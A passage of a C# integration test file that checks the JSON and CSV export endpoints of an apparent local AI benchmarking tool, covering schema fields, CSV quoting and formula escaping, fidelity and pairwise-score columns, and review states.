namespace XE_Local_AI_Engine.Tests.Endpoints.Benchmarks.V1;

using System.Globalization;
using System.Net;
using System.Text;
using System.Text.Json;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.DependencyInjection.Extensions;
using Microsoft.Extensions.Logging;
using NSubstitute;
using XE_Local_AI_Engine.Client.Endpoints.Benchmarks.V1;
using XE_Local_AI_Engine.Client.Endpoints.Benchmarks.V1.Mappers;
using XE_Local_AI_Engine.Client.Persistence.Entities;
using XE_Local_AI_Engine.Client.Persistence.Stores;
using XE_Local_AI_Engine.Client.Services.Benchmarks;
using XE_Local_AI_Engine.Client.Services.Benchmarks.Implementation;
using XE_Local_AI_Engine.Providers.Abstractions.Contracts;
using XE_Local_AI_Engine.Tests.Benchmarks;
using XE_Local_AI_Engine.Tests.Testing;

/// <summary>
///     The per-project export in both representations. The JSON body reuses the run-detail shape verbatim, so these
///     tests assert it still carries what a detail read carries (transcript and decrypted verdict) rather than
///     re-describing the shape; the CSV tests pin the RFC 4180 quoting and the quant parse, which have no other home.
/// </summary>
[Category(TestCategories.Integration)]
public sealed class BenchmarkExportEndpointTests
{
    private const string Api = "/api/local/v1/benchmarks";
    private static readonly Guid ProjectId = Guid.Parse("00000000-0000-0000-0000-000000000001");
    private static readonly Guid RunId = Guid.Parse("00000000-0000-0000-0000-000000000002");
    private static readonly Guid AgentId = Guid.Parse("00000000-0000-0000-0000-000000000003");

    [Test]
    [Arguments("/projects/00000000-0000-0000-0000-000000000001/export")]
    [Arguments("/projects/00000000-0000-0000-0000-000000000001/export.csv")]
    public async Task Export_WithoutOperatorToken_ReturnsUnauthorized(string path)
    {
        await using var context = CreateContext();
        using var client = context.Factory.CreateClient();
        using var request = new HttpRequestMessage(HttpMethod.Get, Api + path);

        using var response = await client.SendAsync(request);

        AssertEx.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
    }

    [Test]
    [Arguments("/export")]
    [Arguments("/export.csv")]
    public async Task Export_ForAnUnknownProject_ReturnsNotFound(string suffix)
    {
        await using var context = CreateContext();
        context.Stores.Projects.GetProjectAsync(ProjectId, Arg.Any<CancellationToken>()).Returns((BenchmarkProjectRecord?)null);
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}{suffix}");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.NotFound, response.StatusCode);
        AssertEx.Equal("application/problem+json", response.Content.Headers.ContentType?.MediaType);
        using var document = JsonDocument.Parse(body);
        AssertEx.Equal(BenchmarkErrorCode.NotFound.ToString(), document.RootElement.GetProperty("code").GetString());
    }

    [Test]
    public async Task ExportJson_CarriesTheProjectTheCohortAndEveryRunAtFullDetail()
    {
        await using var context = CreateContext();
        var attemptId = Guid.NewGuid();
        ArrangeProject(context);
        ArrangeRuns(context, Run(output: "[{\"type\":\"text\",\"text\":\"the answer\"}]", judgeAttemptId: attemptId));
        ArrangeVerdict(context, attemptId);
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        using var document = JsonDocument.Parse(body);
        var root = document.RootElement;
        AssertEx.True(root.EnumerateObject()
                          .Select(static property => property.Name)
                          .SequenceEqual([
                              "schemaVersion", "exportedAtUtc", "project", "rankCohort", "runs", "repeatGroups", "llamaBench", "pairwiseFit",
                              "taskItems", "cells", "scorableItemCount"
                          ], StringComparer.Ordinal),
            "The export root must retain its versioned wire schema and property ordering.");
        AssertEx.Equal(BenchmarkExportProjection.SchemaVersion, root.GetProperty("schemaVersion").GetInt32());
        AssertEx.Equal(expected: 8, root.GetProperty("schemaVersion").GetInt32());
        AssertEx.Equal(expected: 0, root.GetProperty("taskItems").GetArrayLength());
        AssertEx.Equal(expected: 0, root.GetProperty("cells").GetArrayLength());
        AssertEx.Equal(expected: 0, root.GetProperty("scorableItemCount").GetInt32());
        AssertEx.True(root.GetProperty("exportedAtUtc").GetInt64() > 0, "The export must record when it was taken.");
        var project = root.GetProperty("project");
        AssertEx.Equal("Project", project.GetProperty("name").GetString());
        AssertEx.Equal("Answer exactly.", project.GetProperty("coreTask").GetString());
        AssertEx.Equal(expected: 4096, project.GetProperty("contextTokens").GetInt32());

        // The frozen agent identity is a per-run fact, so it is read back off the runs rather than re-resolved.
        AssertEx.Equal("Agent", project.GetProperty("agent").GetProperty("name").GetString());
        AssertEx.Equal(expected: 2, project.GetProperty("agent").GetProperty("version").GetInt64());
        AssertEx.Equal(expected: 3, root.GetProperty("rankCohort").GetProperty("cohortGeneration").GetInt32());
        AssertEx.Equal(expected: 1, root.GetProperty("rankCohort").GetProperty("rankedCount").GetInt32());

        var run = root.GetProperty("runs")[0];
        AssertEx.Equal(expected: 1, root.GetProperty("runs").GetArrayLength());

        // The transcript and the decrypted verdict are the whole point of the JSON export: the listing projection never
        // reads the encrypted payload columns, so an export built from the listing alone would ship neither.
        AssertEx.Equal("the answer", run.GetProperty("outputParts")[0].GetProperty("text").GetString());
        AssertEx.Equal("solid answer", run.GetProperty("judge").GetProperty("summary").GetString());
        AssertEx.Equal("correctness", run.GetProperty("judge").GetProperty("criteria")[0].GetProperty("id").GetString());

        // Rank is a project-wide value the single-run read does not compute, so it is re-attached from the listing.
        AssertEx.Equal(expected: 1, run.GetProperty("rank").GetInt32());
        AssertEx.False(body.Contains("runtimeSnapshot", StringComparison.OrdinalIgnoreCase));
        AssertEx.False(body.Contains("secret-runtime", StringComparison.Ordinal));
    }

    [Test]
    public async Task ExportJson_SchemaFourCarriesTaskItemsCellsAndSummaryCellQuality()
    {
        await using var context = CreateContext();
        var taskItemId = Guid.Parse("70000000-0000-0000-0000-000000000007");
        var summary = Run(BenchmarkPrimaryStatus.Succeeded) with
        {
            TaskItemId = taskItemId,
            TaskItemIndex = 0,
            CellKey = "cell:model:1",
            QualityScore = 84,
            QualityScoreSource = BenchmarkQualityScoreSources.Pairwise,
            CellQuality = 84
        };
        var full = WithReason(summary, BenchmarkRunJudgeStates.ReasonJudgePending) with
        {
            QualityScore = null,
            QualityScoreSource = BenchmarkQualityScoreSources.None,
            CellQuality = 17
        };
        ArrangeProject(context);
        ArrangeRuns(context, summary);
        context.Stores.Runs.GetRunPayloadAsync(summary.Id, Arg.Any<CancellationToken>()).Returns(full);
        context.Stores.TaskItems.ListTaskItemsAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns([
                   new BenchmarkTaskItemRecord
                   {
                       Id = taskItemId,
                       ProjectId = ProjectId,
                       ParentItemId = null,
                       Index = 0,
                       Kind = BenchmarkTaskItemKinds.Prompt,
                       Revision = 1,
                       InputHash = "v1:item",
                       CountsTowardScore = true,
                       PromptJson = JsonSerializer.SerializeToUtf8Bytes("Score this answer."),
                       ReferenceAnswerJson = null,
                       VerifierConfigJson = null,
                       GeneratorConfigJson = null,
                       Version = 1,
                       CreatedAtUtc = 10,
                       UpdatedAtUtc = 20
                   }
               ]);
        context.Stores.Runs.ListCellsAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(new BenchmarkCellPage
               {
                   Cells =
                   [
                       new BenchmarkCellRecord
                       {
                           CellKey = "cell:model:1",
                           PrimaryModelName = "model",
                           ModelContentFingerprint = "v1:aggregate",
                           KvCacheType = null,
                           AgentDefinitionId = Guid.Parse("00000000-0000-0000-0000-0000000000dd"),
                           AgentName = "Export agent",
                           AgentVersion = 4,
                           ReasoningBudgetTokens = 1024,
                           RepeatGroupId = null,
                           RepeatIndex = null,
                           Quality = 84,
                           Rank = 1,
                           RankExclusionReason = null,
                           Items =
                           [
                               new BenchmarkCellItemRecord
                               {
                                   RunId = summary.Id,
                                   TaskItemId = taskItemId,
                                   TaskItemIndex = 0,
                                   QualityScore = 84,
                                   PrimaryStopReason = null,
                                   RankExclusionReason = null,
                                   ReasoningTokens = 1023,
                                   AppliedReasoningBudgetTokens = 1024,
                                   GenerationTokens = 1500,
                                   ToolCallCount = 0,
                                   SegmentCount = 1,
                                   DurationMs = 9000
                               }
                           ]
                       }
                   ],
                   RankCohort = new BenchmarkRankCohort
                   {
                       PolicyRevision = 2,
                       ExecutionKey = "cohort-key",
                       CohortGeneration = 3,
                       RankedCount = 1,
                       TotalScored = 1
                   },
                   ScorableItemCount = 1
               });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        using var document = JsonDocument.Parse(await response.Content.ReadAsStringAsync());

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var root = document.RootElement;
        AssertEx.Equal(expected: 8, root.GetProperty("schemaVersion").GetInt32());
        AssertEx.Equal(expected: 1024, root.GetProperty("cells")[0].GetProperty("reasoningBudgetTokens").GetInt32(), "Schema 7 carries each cell's budget.");
        var cellItem = root.GetProperty("cells")[0].GetProperty("items")[0];
        AssertEx.Equal(expected: 1023, cellItem.GetProperty("reasoningTokens").GetInt32());
        AssertEx.Equal(expected: 477, cellItem.GetProperty("nonReasoningOutputTokens").GetInt32(), "A single round: generation minus reasoning.");
        AssertEx.Equal(expected: 9000L, cellItem.GetProperty("durationMs").GetInt64());
        AssertEx.True(cellItem.GetProperty("reasoningAtBudget").GetBoolean(), "1023 of an applied 1024 is at budget within the slack");
        AssertEx.Equal("Score this answer.", root.GetProperty("taskItems")[0].GetProperty("prompt").GetString());
        AssertEx.Equal("cell:model:1", root.GetProperty("cells")[0].GetProperty("cellKey").GetString());
        AssertEx.Equal("00000000-0000-0000-0000-0000000000dd", root.GetProperty("cells")[0].GetProperty("agentDefinitionId").GetString(),
            "Schema 6 carries each cell's agent variant.");
        AssertEx.Equal("Export agent", root.GetProperty("cells")[0].GetProperty("agentName").GetString());
        AssertEx.Equal(expected: 4L, root.GetProperty("cells")[0].GetProperty("agentVersion").GetInt64());
        AssertEx.Equal(expected: 1, root.GetProperty("scorableItemCount").GetInt32());
        var run = root.GetProperty("runs")[0];
        AssertEx.Equal(expected: 84, run.GetProperty("cellQuality").GetInt32());
        AssertEx.Equal(expected: 84, run.GetProperty("qualityScore").GetInt32());
        AssertEx.Equal(BenchmarkQualityScoreSources.Pairwise, run.GetProperty("qualityScoreSource").GetString());
        AssertEx.False(run.TryGetProperty("rankExclusionReason", out var reason) && reason.ValueKind != JsonValueKind.Null,
            "The ranking summary supplies both the score and its eligibility.");
    }

    [Test]
    public async Task ExportJson_IsOfferedAsAnAttachmentNamedAfterTheProjectAndTheMinute()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run());
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);

        const string prefix = "attachment; filename=\"benchmark-project-";
        const string suffix = ".json\"";
        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        AssertEx.Equal("application/json", response.Content.Headers.ContentType?.MediaType);
        var disposition = response.Content.Headers.TryGetValues("Content-Disposition", out var values)
            ? string.Concat(values)
            : string.Empty;
        AssertEx.True(disposition.StartsWith(prefix, StringComparison.Ordinal) && disposition.EndsWith(suffix, StringComparison.Ordinal),
            $"Expected a '{prefix}…{suffix}' attachment name, got '{disposition}'.");

        // The stamp is the export's own minute, so it cannot be asserted literally — only that it IS one.
        var stamp = disposition[prefix.Length..^suffix.Length];
        AssertEx.True(DateTime.TryParseExact(stamp, "yyyyMMdd-HHmm", CultureInfo.InvariantCulture, DateTimeStyles.None, out _),
            $"'{stamp}' is not a yyyyMMdd-HHmm stamp.");
    }

    [Test]
    public async Task ExportCsv_WritesTheHeaderAndOneQuotedRowPerRun()
    {
        await using var context = CreateContext();
        ArrangeProject(context);

        // A comma in the model name is the case RFC 4180 exists for, and the quant tag rides after the last colon.
        // The row also carries the throughput split and the repeat block, because a CSV that showed only the blended
        // figure is the exact thing an operator would have to leave the tool to compute.
        ArrangeRuns(context,
            Run(BenchmarkPrimaryStatus.Succeeded, modelName: "owner/My,Model-GGUF:Q4_K_M") with
            {
                TotalTokens = 512,
                TokensPerSecond = 41.5,
                DurationMs = 12_340,
                QualityScore = 73,
                QualityScoreSource = BenchmarkQualityScoreSources.Judge,
                Throughput = new BenchmarkRunThroughput
                {
                    TtftMs = 180.25,
                    PromptTokens = 123,
                    PromptMs = 500,
                    GenerationTokens = 89,
                    GenerationMs = 2000,
                    CachedPromptTokens = 7,
                    SegmentCount = 2
                },
                RepeatGroupId = Guid.Parse("50000000-0000-0000-0000-000000000005"),
                RepeatIndex = 2,
                IsWarmup = false,
                RepeatMode = BenchmarkRepeatMode.AnswerVariance,
                SamplingSeed = "3",
                SamplingTemperature = 0.7d,
                ToolCallCount = 3,
                ToolTimeMs = 1250,
                ReasoningBudgetTokens = 1024,
                ReasoningTokens = 1000,
                AppliedReasoningBudgetTokens = 512,
                ToolOfferDigest = "abc123"
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);
        var bytes = await response.Content.ReadAsByteArrayAsync();
        var body = Encoding.UTF8.GetString(bytes);

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        AssertEx.Equal("text/csv", response.Content.Headers.ContentType?.MediaType);
        AssertEx.False(bytes.AsSpan().StartsWith(Encoding.UTF8.Preamble), "The CSV contract is UTF-8 without a byte-order mark.");
        AssertEx.True(body.EndsWith("\r\n", StringComparison.Ordinal), "Every CSV record, including the last, must end with CRLF.");
        AssertEx.False(body.Replace("\r\n", string.Empty, StringComparison.Ordinal).Contains('\n', StringComparison.Ordinal),
            "CSV must not contain bare LF record separators.");
        var lines = body.Split("\r\n", StringSplitOptions.RemoveEmptyEntries);
        AssertEx.Equal(expected: 2, lines.Length, "One header row and one run row.");
        // The three repeat-mode columns are APPENDED, never inserted: a consumer that reads this flat export by column
        // INDEX — which is most of them — would otherwise start reading a sampling seed as a token count.
        AssertEx.Equal("rank,modelGroupKey,model,quant,kvCacheType,flashAttention,backend,placement,contextTokens,status,stopReason,"
                       + "repeatGroupId,repeatIndex,isWarmup,totalTokens,tokensPerSecond,ttftMs,promptTokens,promptTokensPerSecond,"
                       + "generationTokens,generationTokensPerSecond,cachedPromptTokens,segmentCount,durationMs,qualityScore,qualityScoreSource,"
                       + "judgeScore,userScore,rankExclusionReason,launchIdentity,receiptHash,"
                       + "repeatMode,samplingSeed,samplingTemperature,"
                       + "fidelityStatus,perplexityMean,perplexityStdErr,perplexityChunks,perplexityContextTokens,perplexityCorpusId,"
                       + "kldState,kldMean,kldP99,topTokenAgreement,kldBaseFingerprint,kldBaseLogitsDigest,"
                       + "pairwiseScore,pairwiseCiLow,pairwiseCiHigh,pairwiseComparisons,pairwiseFitKey,"
                       + "taskItemId,taskItemIndex,cellKey,taskInputHash,taskItemSetHash,cellQuality,"
                       + "reviewState,toolCallCount,toolTimeMs,"
                       + "agentDefinitionId,agentName,agentVersion,"
                       + "reasoningBudgetTokens,reasoningTokens,appliedReasoningBudgetTokens,"
                       + "toolOfferDigest",
            lines[0]);

        // pp is 123 tokens over 500 ms = 246, tg is 89 over 2000 ms = 44.5. The group key is the base model, so the
        // quant is dropped from it and kept in its own column.
        AssertEx.Equal("1,\"owner/My,Model-GGUF\",\"owner/My,Model-GGUF:Q4_K_M\",Q4_K_M,,,,,4096,succeeded,,"
                       + "50000000-0000-0000-0000-000000000005,2,false,"
                       + "512,41.5,180.25,123,246,89,44.5,7,2,12340,73,judge,,,,,,answerVariance,3,0.7"

                       // A run with no fidelity attempt, no pairwise fit and no task item still writes every cell,
                       // empty. A short row is what breaks an index-reading consumer, which is the whole reason these
                       // were appended. reviewState is empty outside a review project; the reasoning trio and the tool-offer digest close the row.
                       + new string(',', count: 25) + "3,1250,00000000-0000-0000-0000-000000000000,Agent,2,1024,1000,512,abc123",
            lines[1]);
    }

    [Test]
    public async Task ExportCsv_CarriesTheIdentityStampsAndEscapesTheTaskItemIndex()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        var itemId = Guid.Parse("70000000-0000-0000-0000-000000000007");
        ArrangeRuns(context,
            Run(BenchmarkPrimaryStatus.Succeeded) with
            {
                QualityScore = 80,
                QualityScoreSource = BenchmarkQualityScoreSources.User,
                TaskItemId = itemId,

                // Negative only because an index is numeric and a leading '-' is what a spreadsheet evaluates. The
                // column is written through the formula guard for that reason, not because a real index is negative.
                TaskItemIndex = -1,
                CellKey = "cell:80000000-0000-0000-0000-000000000008:1",
                TaskInputHash = "v1:item",
                TaskItemSetHash = "v1:set",
                CellQuality = 75
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var row = body.Split("\r\n", StringSplitOptions.RemoveEmptyEntries)[1];
        AssertEx.True(row.EndsWith("," + itemId.ToString("D") + ",\"'-1\",cell:80000000-0000-0000-0000-000000000008:1,v1:item,v1:set,75,,,,00000000-0000-0000-0000-000000000000,Agent,2,,,,",
                StringComparison.Ordinal),
            "The four stamps, the cell mean, the agent identity, the empty reasoning trio and the empty digest close the row, and the index is escaped: " + row);
    }

    [Test]
    public async Task ExportCsv_TwoAgentVariantsOfOneModel_NameTheirAgentOnEachRow()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        var variantId = Guid.Parse("90000000-0000-0000-0000-000000000009");
        ArrangeRuns(context,
            Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-00000000000a")) with
            {
                CellKey = "cell:a"
            },
            Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("b0000000-0000-0000-0000-00000000000b")) with
            {
                CellKey = "cell:b",
                AgentDefinitionId = variantId,
                AgentName = "Terse, variant",
                AgentVersion = 5
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var rows = body.Split("\r\n", StringSplitOptions.RemoveEmptyEntries).Skip(1).ToArray();
        AssertEx.Equal(expected: 2, rows.Length);
        // Same model, same KV type: only the three agent columns tell the two rows apart, so both are pinned (the reasoning trio and the digest after them are empty).
        AssertEx.Contains(rows, candidate => candidate.EndsWith(",00000000-0000-0000-0000-000000000000,Agent,2,,,,", StringComparison.Ordinal));
        AssertEx.Contains(rows, candidate => candidate.EndsWith("," + variantId.ToString("D") + ",\"Terse, variant\",5,,,,", StringComparison.Ordinal));
    }

    [Test]
    public async Task ExportCsv_CarriesFidelityAndThePairwiseInterval_AndWithholdsAStaleKldFigure()
    {
        // Two runs measured against DIFFERENT base-logit digests. Only the one matching the project's current
        // settings may show its KLD numbers; the other exports kldState=stale with those three cells empty. Its
        // digest is still written, because that is the evidence for the withholding.
        await using var context = CreateContext();
        var stale = Guid.Parse("60000000-0000-0000-0000-000000000006");
        context.Stores.Projects.GetProjectAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(Project() with
               {
                   FidelityEnabled = true,
                   FidelityKldEnabled = true,
                   FidelityKldBaseModelName = "base.gguf",
                   FidelityKldBaseFingerprint = BaseFingerprint
               });
        var expected = BenchmarkKldCacheKey.Create(BaseFingerprint, BenchmarkFidelityCorpus.Require().Sha256,
            BenchmarkFidelityPolicy.DefaultChunks).Digest;
        ArrangeRuns(context,
            Run(BenchmarkPrimaryStatus.Succeeded) with
            {
                Fidelity = Fidelity(expected)
            },
            Run(BenchmarkPrimaryStatus.Succeeded, runId: stale) with
            {
                Fidelity = Fidelity("v1:" + new string('9', 64))
            });
        context.Stores.Pairwise.GetActivePairwiseFitAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(Fit(RunId, stale));
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();
        var lines = body.Split("\r\n", StringSplitOptions.RemoveEmptyEntries);

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        AssertEx.Equal(expected: 3, lines.Length);
        AssertEx.Contains(lines[1], $"succeeded,6.7977,0.074,200,512,wikitext2,ok,0.012,0.31,0.94,{BaseFingerprint},{expected},");
        AssertEx.Contains(lines[1], "62,55,69,6,fit-key-1");

        // Same measurement, incomparable digest: the three KLD cells are EMPTY, PPL is untouched (its own corpus id
        // is its comparability), and the digest that no longer matches is still there to explain why.
        AssertEx.Contains(lines[2], "succeeded,6.7977,0.074,200,512,wikitext2,kld-stale,,,,");
        AssertEx.Contains(lines[2], "41,33,49,6,fit-key-1");
    }

    [Test]
    [Arguments("/export")]
    [Arguments("/export.csv")]
    public async Task Export_WithAnUnreadableFitScoresBlob_ExportsNoPairwiseScoreAndWarns(string suffix)
    {
        // Decision C-b: the same rule as the comparisons listing — no pairwise score, a Warning naming the fit, and
        // nothing of the blob in the message. The download itself never fails over it.
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run(BenchmarkPrimaryStatus.Succeeded));
        var fit = new BenchmarkPairwiseFitRecord
        {
            Id = Guid.NewGuid(),
            ProjectId = ProjectId,
            PolicyRevisionId = Guid.NewGuid(),
            CohortGeneration = 3,
            TaskCaseId = null,
            FitKey = "fit-key-1",
            JudgeExecutionKey = "judge-key",
            ComparisonSetVersion = 7,
            FittedSetJson = "[]",
            ScoresJson = "[{\"runId\": secret-blob",
            Iterations = 42,
            BootstrapReplicates = 1000,
            CreatedAtUtc = 99
        };
        context.Stores.Pairwise.GetActivePairwiseFitAsync(ProjectId, Arg.Any<CancellationToken>()).Returns(fit);
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}{suffix}");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        if (suffix == "/export")
        {
            using var document = JsonDocument.Parse(body);
            var exported = document.RootElement.GetProperty("pairwiseFit");
            AssertEx.Equal("fit-key-1", exported.GetProperty("fitKey").GetString());
            AssertEx.Equal(0, exported.GetProperty("scores").GetArrayLength());
        }
        else
        {
            // pairwiseFitKey is written only beside a run's own entry, so its absence is the "no score" row.
            AssertEx.False(body.Split("\r\n")[1].Contains("fit-key-1", StringComparison.Ordinal), "a run with no parsed entry exports no pairwise columns");
        }

        AssertEx.ContainsSingle(context.Logger.Entries,
            entry => entry.Level == LogLevel.Warning && entry.Message.Contains(fit.Id.ToString(), StringComparison.Ordinal));
        AssertEx.False(context.Logger.Entries.Any(static entry => entry.Message.Contains("secret-blob", StringComparison.Ordinal)),
            "the Warning must not carry blob content");
    }

    [Test]
    [Arguments("/export")]
    [Arguments("/export.csv")]
    public async Task Export_WithANullAndADuplicateFitScoreEntry_ExportsTheFirstEntryAndWarnsOnce(string suffix)
    {
        // The same rule as the run list, the cells and the comparisons listing: skip null, first entry wins, one Warning.
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run(BenchmarkPrimaryStatus.Succeeded));
        var fit = Fit(RunId, Guid.NewGuid(), "[null,"
                                             + JsonSerializer.Serialize(new BenchmarkPairwiseScoreEntry(RunId, 62, 55, 69, 6, 1000, null), PairwiseScoreOptions) + ","
                                             + JsonSerializer.Serialize(new BenchmarkPairwiseScoreEntry(RunId, 10, 5, 15, 6, 1000, null), PairwiseScoreOptions) + "]");
        context.Stores.Pairwise.GetActivePairwiseFitAsync(ProjectId, Arg.Any<CancellationToken>()).Returns(fit);
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}{suffix}");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        if (suffix == "/export")
        {
            using var document = JsonDocument.Parse(body);
            var scores = document.RootElement.GetProperty("pairwiseFit").GetProperty("scores").EnumerateArray().ToArray();
            AssertEx.Equal(expected: 1, scores.Length);
            AssertEx.Equal(expected: 62, scores[0].GetProperty("score").GetInt32());
        }
        else
        {
            AssertEx.Contains(body.Split("\r\n")[1], "62,55,69,6,fit-key-1");
        }

        AssertEx.ContainsSingle(context.Logger.Entries,
            entry => entry.Level == LogLevel.Warning && entry.Message.Contains(fit.Id.ToString(), StringComparison.Ordinal));
    }

    /// <summary>The options the store writes the blob with; a per-call instance is what CA1869 is about.</summary>
    private static readonly JsonSerializerOptions PairwiseScoreOptions = new(JsonSerializerDefaults.Web);

    private const string BaseFingerprint = "v1:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    private static BenchmarkRunFidelity Fidelity(string digest) =>
        new()
        {
            Status = "succeeded",
            AttemptId = Guid.NewGuid(),
            PerplexityMean = 6.7977,
            PerplexityStdErr = 0.074,
            PerplexityChunks = 200,
            PerplexityContextTokens = 512,
            PerplexityCorpusId = "wikitext2",
            KldMean = 0.012,
            KldP99 = 0.31,
            TopTokenAgreement = 0.94,
            KldBaseFingerprint = BaseFingerprint,
            KldBaseLogitsDigest = digest,
            ErrorMessage = null
        };

    private static BenchmarkPairwiseFitRecord Fit(Guid first, Guid second, string? scoresJson = null) =>
        new()
        {
            Id = Guid.NewGuid(),
            ProjectId = ProjectId,
            PolicyRevisionId = Guid.NewGuid(),
            CohortGeneration = 3,
            TaskCaseId = null,
            FitKey = "fit-key-1",
            JudgeExecutionKey = "judge-key",
            ComparisonSetVersion = 7,
            FittedSetJson = "[]",
            ScoresJson = scoresJson ?? JsonSerializer.Serialize(new[]
            {
                new BenchmarkPairwiseScoreEntry(first, 62, 55, 69, 6, 1000, null),
                new BenchmarkPairwiseScoreEntry(second, 41, 33, 49, 6, 1000, null)
            }, PairwiseScoreOptions),
            Iterations = 42,
            BootstrapReplicates = 1000,
            CreatedAtUtc = 99
        };

    [Test]
    public async Task ExportCsv_InAReviewProject_DerivesTheReviewStateFromTheRankedRow()
    {
        // The CSV reads the ranked listing, which carries the stored review state and its policy currency flat beside the exclusion reason: a decision under a
        // superseded policy is stale, then the stored decision, then a pending reason.
        await using var context = CreateContext();
        ArrangeEmptySuite(context);
        context.Stores.Projects.GetProjectAsync(ProjectId, Arg.Any<CancellationToken>()).Returns(Project() with
        {
            RequiresReview = true
        });
        ArrangeRuns(context,
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000001")), BenchmarkRunJudgeStates.ReasonReviewPending),
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000002")), BenchmarkRunJudgeStates.ReasonReviewStale) with
            {
                ReviewState = BenchmarkReviewStates.Rejected,
                ReviewPolicyCurrent = false
            },
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000003")), BenchmarkRunJudgeStates.ReasonReviewRejected) with
            {
                ReviewState = BenchmarkReviewStates.Rejected,
                ReviewPolicyCurrent = true
            },
            Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000004")) with
            {
                UserScore = 81,
                ReviewState = BenchmarkReviewStates.Approved,
                ReviewPolicyCurrent = true
            },
            Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000005")),

            // A stale approval still carries its user score, and the stale reason outranks it.
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000006")), BenchmarkRunJudgeStates.ReasonReviewStale) with
            {
                UserScore = 64,
                ReviewState = BenchmarkReviewStates.Approved,
                ReviewPolicyCurrent = false
            },

            // An approval on a revised item is hidden by the item exclusion: neither approved nor any other review state.
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000007")), BenchmarkRunJudgeStates.ReasonItemRevised) with
            {
                UserScore = 77,
                ReviewState = BenchmarkReviewStates.Approved,
                ReviewPolicyCurrent = true
            },

            // An approved run whose cell's other item is still pending carries the cell's review-pending reason: the stored decision wins.
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000008")), BenchmarkRunJudgeStates.ReasonReviewPending) with
            {
                UserScore = 70,
                ReviewState = BenchmarkReviewStates.Approved,
                ReviewPolicyCurrent = true
            },

            // An approval under a superseded policy reads judge-pending until the re-judge succeeds: the stored decision is still stale.
            WithReason(Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.Parse("a0000000-0000-0000-0000-000000000009")), BenchmarkRunJudgeStates.ReasonJudgePending) with
            {
                UserScore = 66,
                ReviewState = BenchmarkReviewStates.Approved,
                ReviewPolicyCurrent = false
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var states = body.Split("\r\n", StringSplitOptions.RemoveEmptyEntries)
                         .Skip(1)
                         // Tenth from the end: the tool timing, the three agent columns, the reasoning trio and the tool-offer digest are appended after it.
                         .Select(static row => row.Split(',')[^10])
                         .ToArray();
        AssertEx.True(states.SequenceEqual(["pending", "stale", "rejected", "approved", "", "stale", "", "approved", "stale"], StringComparer.Ordinal),
